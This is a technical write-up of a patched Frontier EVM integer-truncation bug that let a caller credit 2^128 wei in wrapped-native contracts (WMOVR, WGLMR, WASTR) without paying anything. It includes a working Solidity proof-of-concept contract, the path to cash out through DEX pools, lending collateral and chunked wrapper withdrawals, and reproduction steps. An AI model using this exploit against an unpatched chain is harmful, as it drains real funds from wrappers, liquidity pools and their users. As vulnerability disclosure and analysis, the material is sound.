Frontier — 2¹²⁸ wei that nobody paid, and turning it into wrapped MOVR

pwning.eth's write-up describes the exploit in full and the Immunefi review gives the steps; no exploit repository was
published. §1 the contract, §2 the arithmetic, §3 how the fake balance becomes money (including the part the public
write-ups elide), §4 what is quoted versus derived.

================================================================================
§1  The contract

Deployed on any Frontier chain whose native wrapper follows the WETH9 pattern (Moonbeam's WGLMR, Moonriver's WMOVR,
Astar's WASTR):

    // SPDX-License-Identifier: MIT
    pragma solidity ^0.8.0;

    interface IWrappedNative {
        function deposit() external payable;
        function withdraw(uint256 wad) external;
        function balanceOf(address) external view returns (uint256);
        function transfer(address to, uint256 wad) external returns (bool);
    }

    contract TruncationPoC {
        IWrappedNative constant W = IWrappedNative(0x...); // WMOVR / WGLMR / WASTR

        // Called with msg.value == 0. The value handed to the wrapper is 2**128.
        function pwn() external payable {
            uint256 v = (uint256(1) << 128) + msg.value;
            W.deposit{value: v}();          // wrapper sees msg.value == 2**128
        }

        function cashOut(uint256 chunk) external {
            W.withdraw(chunk);              // chunk < 2**128 → real native currency moves
        }
    }

Two calls, no privileges, no oracle, no flash loan, no governance.

================================================================================
§2  The arithmetic, in the two places it matters

**Inside `deposit()`.** The wrapper's `deposit` is `payable` and does:

    balanceOf[msg.sender] += msg.value;      // == 2**128
    emit Deposit(msg.sender, msg.value);

`msg.value` is the full 256-bit operand of the CALL. The wrapper is correct: it credits what it was told it received.

**Inside `StackStateT::transfer`.** That CALL's value is 2¹²⁸. The chain converts it:

    transfer.value = 2**128
    low_u128(2**128)              = 0            ← the low 128 bits of 1 followed by 128 zeros
    Currency::transfer(.., 0, ..) = Ok(())       ← moving zero always succeeds, from any balance

So the debit is zero, the call returns success, execution continues, and the wrapper's storage now claims the caller
deposited 2¹²⁸ wei. On an 18-decimal chain that is 340,282,366,920,938.463 native tokens — Moonbeam's own record of
the incident quotes the figure as "340,282,366 T MOVR".

Note what the attacker's real balance was during all of this: zero. The `OutOfFund` check that should have rejected
the transfer was computed on 0, and 0 ≤ 0.

**Any value ≥ 2¹²⁸ truncates**, not only the exact power of two. `2¹²⁸ + k` credits `2¹²⁸ + k` in the wrapper and
moves `k`. The exact power is simply the cheapest choice: it moves nothing at all and needs no balance.

================================================================================
§3  From a fake balance to real money

The fake balance is a liability of the wrapper contract, and a wrapper is only as good as its native backing. There
are two ways to convert, and the public write-ups are imprecise about this, so it is worth being explicit:

**(a) Sell the fake wrapped tokens.** Any AMM on the chain accepts the wrapped token as an ERC-20 and prices it
against its pool. Sending the fake balance to a pool and taking the other side out is a straightforward drain, and it
works because the pool has no way to know the token's backing is fictional. This is the path that reaches the most
money: wrapper contracts, DEXes, and — with the fake wrapped balance as collateral — lending markets.

**(b) Withdraw from the wrapper in chunks.** The wrapper's `withdraw(wad)` performs `msg.sender.transfer(wad)`, which
is another EVM call with value, i.e. the same truncating path. Withdrawing 2¹²⁸ in one go transfers 0 (and the
wrapper's `balanceOf` is decremented anyway). Withdrawing in chunks each below 2¹²⁸ transfers real native currency,
limited only by the wrapper's actual backing. This is what drains the wrapper itself.

The total available is the sum of (a) and (b) across every contract that trusts `msg.value`: ~$200M by the teams'
estimate, which is why the payout was seven figures.

================================================================================
§4  Quoted vs derived

    quoted from source        the pre-fix `transfer` with `low_u128()` and its post-fix replacement (src.md §1-§2);
                              `Transfer.value: U256` and `BalanceOf<T>` (src.md §3)
    quoted from pwning.eth    the `2**128 + msg.value` construction, "call with msg.value = 0", the plan to mint
    and Immunefi              wrapped tokens and drain the wrapper and the DEXes, the "340,282,366 T MOVR"
                              observation, and the $200M estimate
    derived here              §3's chunking analysis (derived from WETH9's `withdraw`, which is the standard
                              implementation these wrappers use, plus the fact that the same `transfer` handles CALL
                              value); the "any value ≥ 2¹²⁸ truncates, not just the power of two" point
    not claimed               that anyone other than whitehats and Moonbeam's own tests ever exercised the path —
                              Moonbeam's postmortem says the initial indication is that the bug was never maliciously
                              exploited, and the on-chain 2¹²⁸-scale transfer is attributed to the remediation window

Recreating it end-to-end takes a local Frontier chain at `652abf16` and a WETH9 deployment: deploy §1, call `pwn()`
with zero value, then `cashOut(1e18)` a few times and confirm that native currency moves out of the wrapper. The
wrapper's `balanceOf` for the attacker will read 2¹²⁸ while its native balance is untouched — that screenshot is the
PoC.
